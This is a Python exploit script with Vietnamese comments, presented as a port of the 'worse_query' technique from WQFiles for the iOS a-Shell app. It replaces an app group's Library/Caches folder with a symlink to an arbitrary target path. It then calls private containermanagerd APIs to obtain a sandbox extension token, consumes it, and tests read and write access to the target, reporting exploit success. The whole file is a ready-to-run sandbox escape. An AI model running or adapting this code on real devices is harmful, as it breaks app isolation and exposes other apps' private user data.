#!/usr/bin/env python3
# wqfiles_port.py — port logic worse_query từ kolbicz/WQFiles sang Python
# Chạy trong a-Shell. Thực thi thật, không mô phỏng.
# Yêu cầu: a-Shell có App Group (group.AsheKube.a-Shell)

import ctypes
import ctypes.util
import os
import sys
import plistlib

# ============================================================
# 1. Nạp containermanagerd và libsystem_sandbox
# ============================================================

def load_containermanager():
    """Nạp libsystem_containermanager.dylib"""
    path = "/usr/lib/system/libsystem_containermanager.dylib"
    if not os.path.exists(path):
        # thử tìm qua dyld cache
        path = ctypes.util.find_library("system_containermanager")
    if not path:
        raise RuntimeError("Không tìm thấy libsystem_containermanager.dylib")
    return ctypes.CDLL(path)

def load_sandbox():
    """Nạp libsystem_sandbox.dylib"""
    path = "/usr/lib/system/libsystem_sandbox.dylib"
    if not os.path.exists(path):
        path = ctypes.util.find_library("system_sandbox")
    if not path:
        raise RuntimeError("Không tìm thấy libsystem_sandbox.dylib")
    return ctypes.CDLL(path)

# ============================================================
# 2. Khai báo prototype cho API private của containermanagerd
# ============================================================

class ContainerQuery(ctypes.Structure):
    pass

def setup_prototypes(cm, sb):
    # container_query_create() -> container_query_t*
    cm.container_query_create.restype = ctypes.c_void_p
    cm.container_query_create.argtypes = []

    # container_query_set_class(query, class)
    # class 7 = appGroup, 1 = app, 2 = extension, 3 = daemon
    cm.container_query_set_class.restype = None
    cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint]

    # container_query_set_group_identifiers(query, identifiers)
    cm.container_query_set_group_identifiers.restype = None
    cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]

    # container_query_set_part(query, part)
    # part 3 = Library/Caches
    cm.container_query_set_part.restype = None
    cm.container_query_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint]

    # container_query_get_single_result(query) -> container_query_result_t*
    cm.container_query_get_single_result.restype = ctypes.c_void_p
    cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]

    # container_query_result_get_sandbox_token(result) -> char*
    cm.container_query_result_get_sandbox_token.restype = ctypes.c_char_p
    cm.container_query_result_get_sandbox_token.argtypes = [ctypes.c_void_p]

    # container_query_result_get_error(result) -> const char*
    cm.container_query_result_get_error.restype = ctypes.c_char_p
    cm.container_query_result_get_error.argtypes = [ctypes.c_void_p]

    # container_query_free(query)
    cm.container_query_free.restype = None
    cm.container_query_free.argtypes = [ctypes.c_void_p]

    # sandbox_extension_consume(token) -> int64_t
    sb.sandbox_extension_consume.restype = ctypes.c_int64
    sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]

    # sandbox_extension_release(handle)
    sb.sandbox_extension_release.restype = ctypes.c_int
    sb.sandbox_extension_release.argtypes = [ctypes.c_int64]

# ============================================================
# 3. Logic worse_query
# ============================================================

def get_app_group_container(group_id):
    """Lấy đường dẫn container nhóm của chính tiến trình này"""
    # Dùng containerURLForSecurityApplicationGroupIdentifier qua Foundation
    # Trong a-Shell, ta có thể đọc từ env hoặc thử đường dẫn chuẩn
    # Đường dẫn chuẩn: /private/var/mobile/Containers/Shared/AppGroup/<UUID>
    # Ta cần tìm UUID của group mình
    group_root = "/private/var/mobile/Containers/Shared/AppGroup"
    if not os.path.exists(group_root):
        return None
    # Thử đọc metadata của từng group để tìm group_id
    for entry in os.listdir(group_root):
        meta = os.path.join(group_root, entry, ".com.apple.mobile_container_manager.metadata.plist")
        if os.path.exists(meta):
            try:
                with open(meta, "rb") as f:
                    d = plistlib.load(f)
                if d.get("MCMMetadataIdentifier") == group_id:
                    return os.path.join(group_root, entry)
            except Exception:
                pass
    return None

def worse_query(cm, sb, target_path, group_id):
    """
    Thực thi worse_query:
    1. Xóa Library/Caches trong container nhóm
    2. Tạo symlink trỏ đến target_path
    3. Gọi containermanagerd lấy sandbox token
    4. Consume token
    """
    print(f"[*] worse_query: target={target_path}")
    print(f"[*] group_id={group_id}")

    # Bước 1: tìm container nhóm của chính mình
    group_container = get_app_group_container(group_id)
    if not group_container:
        print(f"[!] Không tìm thấy container nhóm cho {group_id}")
        print("[!] Tiến trình này không sở hữu App Group đó.")
        return None
    print(f"[+] group container: {group_container}")

    caches = os.path.join(group_container, "Library", "Caches")
    print(f"[*] caches path: {caches}")

    # Bước 2: xóa Library/Caches
    try:
        if os.path.islink(caches):
            os.unlink(caches)
        elif os.path.isdir(caches):
            import shutil
            shutil.rmtree(caches)
        elif os.path.exists(caches):
            os.unlink(caches)
        print("[+] Đã xóa Library/Caches")
    except PermissionError as e:
        print(f"[!] Không xóa được Library/Caches: {e}")
        print("[!] Tiến trình không có quyền ghi vào container nhóm.")
        return None

    # Bước 3: tạo symlink
    try:
        os.symlink(target_path, caches)
        print(f"[+] Đã tạo symlink: {caches} -> {target_path}")
    except OSError as e:
        print(f"[!] Không tạo được symlink: {e}")
        return None

    # Bước 4: gọi containermanagerd
    query = cm.container_query_create()
    if not query:
        print("[!] container_query_create() trả về NULL")
        return None

    try:
        cm.container_query_set_class(query, 7)  # appGroup
        cm.container_query_set_group_identifiers(query, group_id.encode())
        cm.container_query_set_part(query, 3)   # Library/Caches

        result = cm.container_query_get_single_result(query)
        if not result:
            err = cm.container_query_result_get_error(query)
            print(f"[!] Không lấy được result: {err}")
            return None

        token = cm.container_query_result_get_sandbox_token(result)
        if not token:
            err = cm.container_query_result_get_error(result)
            print(f"[!] Không lấy được token: {err}")
            return None
        print(f"[+] Đã lấy được token: {token[:32]}...")

        # Bước 5: consume token
        handle = sb.sandbox_extension_consume(token)
        if handle < 0:
            print(f"[!] sandbox_extension_consume thất bại: handle={handle}")
            return None
        print(f"[+] Đã consume token: handle={handle}")

        return handle
    finally:
        cm.container_query_free(query)

# ============================================================
# 4. Kiểm tra đọc ghi thực sự
# ============================================================

def check_access(path):
    """Kiểm tra thực sự đọc ghi được không"""
    print(f"\n[*] Kiểm tra truy cập: {path}")
    if not os.path.exists(path):
        print(f"[!] Đường dẫn không tồn tại")
        return False

    # Đọc
    try:
        if os.path.isdir(path):
            items = os.listdir(path)
            print(f"[+] Liệt kê được: {len(items)} mục")
            for it in items[:5]:
                print(f"    - {it}")
        else:
            with open(path, "rb") as f:
                data = f.read(64)
            print(f"[+] Đọc được: {len(data)} bytes đầu")
    except PermissionError as e:
        print(f"[!] Bị từ chối đọc: {e}")
        return False

    # Ghi thử
    test_file = os.path.join(path, ".wqfiles_test") if os.path.isdir(path) else path + ".test"
    try:
        with open(test_file, "wb") as f:
            f.write(b"wqfiles_test")
        os.unlink(test_file)
        print("[+] Ghi được (đã dọn file test)")
    except PermissionError as e:
        print(f"[!] Bị từ chối ghi: {e}")
        return False

    return True

# ============================================================
# 5. Main
# ============================================================

def main():
    if len(sys.argv) < 2:
        print("Cách dùng: python3 wqfiles_port.py <target_path>")
        print("Ví dụ: python3 wqfiles_port.py /private/var/mobile/Containers/Data/Application")
        sys.exit(1)

    target = sys.argv[1]
    group_id = os.environ.get("WQFILES_GROUP", "group.AsheKube.a-Shell")

    print(f"=== WQFiles port (worse_query) ===")
    print(f"target: {target}")
    print(f"group:  {group_id}")
    print(f"pid:    {os.getpid()}")

    try:
        cm = load_containermanager()
        sb = load_sandbox()
        setup_prototypes(cm, sb)
    except RuntimeError as e:
        print(f"[!] {e}")
        sys.exit(2)

    # Lấy token
    handle = worse_query(cm, sb, target, group_id)
    if handle is None:
        print("\n[!] worse_query thất bại. Không thể truy cập sandbox mục tiêu.")
        print("    Nguyên nhân thường gặp:")
        print("    - Tiến trình không sở hữu App Group (Python con không kế thừa)")
        print("    - Không ghi được vào Library/Caches của container nhóm")
        print("    - containermanagerd từ chối cấp token")
        sys.exit(3)

    # Kiểm tra thực sự
    ok = check_access(target)
    if ok:
        print("\n[+] KHAI THÁC THÀNH CÔNG: truy cập được sandbox mục tiêu")
        sys.exit(0)
    else:
        print("\n[!] Có token nhưng vẫn không truy cập được")
        sys.exit(4)

if __name__ == "__main__":
    main()
